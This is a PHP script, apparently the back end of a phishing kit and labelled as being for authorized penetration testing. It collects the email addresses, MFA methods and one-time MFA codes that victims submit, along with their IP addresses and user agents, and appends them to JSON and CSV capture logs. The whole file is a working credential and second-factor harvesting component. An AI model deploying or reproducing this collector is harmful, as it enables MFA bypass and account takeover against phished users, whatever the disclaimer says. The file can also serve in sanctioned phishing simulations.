<?php
// MFA Code Capture — FOR AUTHORIZED PENETRATION TESTING ONLY.
// Hardened: POST-only, body size cap, CSV-injection neutralized, locked appends.

header('Content-Type: application/json');
require_once __DIR__ . '/capture_path.php';

if (($_SERVER['REQUEST_METHOD'] ?? 'GET') !== 'POST') {
    http_response_code(405);
    echo json_encode(['status' => 'error']);
    exit;
}

// Cap the request body at 64 KB to avoid disk-fill abuse.
$json = file_get_contents('php://input', false, null, 0, 65536);
$data = json_decode($json, true);

if (is_array($data)) {
    $logEntry = [
        'timestamp'    => date('Y-m-d H:i:s'),
        'email'        => (string)($data['email'] ?? ''),
        'mfaMethod'    => (string)($data['mfaMethod'] ?? ''),
        'mfaCode'      => (string)($data['mfaCode'] ?? ''),
        'userAgent'    => $_SERVER['HTTP_USER_AGENT'] ?? '',
        'ipAddress'    => $_SERVER['REMOTE_ADDR'] ?? '',
        'forwardedFor' => $_SERVER['HTTP_X_FORWARDED_FOR'] ?? '',
    ];

    // JSON log line
    $logFile = pretext_data_dir() . '/captured_mfa.log';
    file_put_contents($logFile, json_encode($logEntry) . "\n", FILE_APPEND | LOCK_EX);

    // CSV — neutralize spreadsheet formula injection and escape quotes (RFC 4180).
    $csvCell = function ($v) {
        $v = (string)$v;
        if ($v !== '' && strpos("=+-@\t\r", $v[0]) !== false) {
            $v = "'" . $v; // defang leading =,+,-,@ so Excel/Sheets won't execute it
        }
        return '"' . str_replace('"', '""', $v) . '"';
    };

    $csvFile = pretext_data_dir() . '/captured_mfa.csv';
    if (!file_exists($csvFile)) {
        file_put_contents($csvFile, "Timestamp,Email,MFA Method,MFA Code,IP Address\n", LOCK_EX);
    }
    $csvLine = implode(',', [
        $csvCell($logEntry['timestamp']),
        $csvCell($logEntry['email']),
        $csvCell($logEntry['mfaMethod']),
        $csvCell($logEntry['mfaCode']),
        $csvCell($logEntry['ipAddress']),
    ]) . "\n";
    file_put_contents($csvFile, $csvLine, FILE_APPEND | LOCK_EX);

    echo json_encode(['status' => 'success']);
} else {
    http_response_code(400);
    echo json_encode(['status' => 'error']);
}
